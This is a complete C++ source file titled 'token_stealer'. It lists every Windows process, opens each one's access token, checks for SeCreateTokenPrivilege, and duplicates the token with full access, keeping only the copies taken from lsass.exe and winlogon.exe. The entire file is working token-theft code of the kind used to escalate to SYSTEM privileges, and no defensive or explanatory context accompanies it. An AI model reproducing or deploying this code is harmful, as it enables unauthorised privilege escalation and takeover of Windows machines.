#include "pch.h"
#include "token_stealer.h"
#include <tlhelp32.h>
#include <vector>

namespace {

bool HasSeCreateTokenPrivilege(HANDLE hToken) {
    LUID luid;
    if (!LookupPrivilegeValue(NULL, SE_CREATE_TOKEN_NAME, &luid)) {
        return false;
    }

    DWORD length = 0;
    GetTokenInformation(hToken, TokenPrivileges, NULL, 0, &length);
    if (GetLastError() != ERROR_INSUFFICIENT_BUFFER) return false;

    std::vector<BYTE> buffer(length);
    PTOKEN_PRIVILEGES pPrivs = (PTOKEN_PRIVILEGES)buffer.data();

    if (GetTokenInformation(hToken, TokenPrivileges, pPrivs, length, &length)) {
        for (DWORD i = 0; i < pPrivs->PrivilegeCount; i++) {
            if (pPrivs->Privileges[i].Luid.LowPart == luid.LowPart &&
                pPrivs->Privileges[i].Luid.HighPart == luid.HighPart) {
                return true;
            }
        }
    }

    return false;
}

} // namespace

std::vector<HANDLE> ScanAndStealTokens() {
    std::vector<HANDLE> stolenTokens;
    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot == INVALID_HANDLE_VALUE) return stolenTokens;

    PROCESSENTRY32W pe;
    pe.dwSize = sizeof(PROCESSENTRY32W);

    if (!Process32FirstW(hSnapshot, &pe)) {
        CloseHandle(hSnapshot);
        return stolenTokens;
    }

    do {
        if (pe.th32ProcessID == 0 || pe.th32ProcessID == 4)
            continue;

        HANDLE hProcess = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, pe.th32ProcessID);
        if (!hProcess) {
            hProcess = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pe.th32ProcessID);
        }

        if (!hProcess) continue;

        HANDLE hToken = NULL;
        if (!OpenProcessToken(hProcess, TOKEN_QUERY | TOKEN_DUPLICATE, &hToken)) {
            CloseHandle(hProcess);
            continue;
        }

        if (!HasSeCreateTokenPrivilege(hToken)) {
            CloseHandle(hToken);
            CloseHandle(hProcess);
            continue;
        }

        HANDLE hNewToken = NULL;
        if (DuplicateTokenEx(
            hToken,
            TOKEN_ALL_ACCESS,
            NULL,
            SecurityImpersonation,
            TokenPrimary,
            &hNewToken)) {
            if (_wcsicmp(pe.szExeFile, L"lsass.exe") != 0 &&
                _wcsicmp(pe.szExeFile, L"winlogon.exe") != 0) {
                CloseHandle(hNewToken);
            } else {
                stolenTokens.push_back(hNewToken);
            }
        }

        CloseHandle(hToken);
        CloseHandle(hProcess);

    } while (Process32NextW(hSnapshot, &pe));

    CloseHandle(hSnapshot);
    return stolenTokens;
}
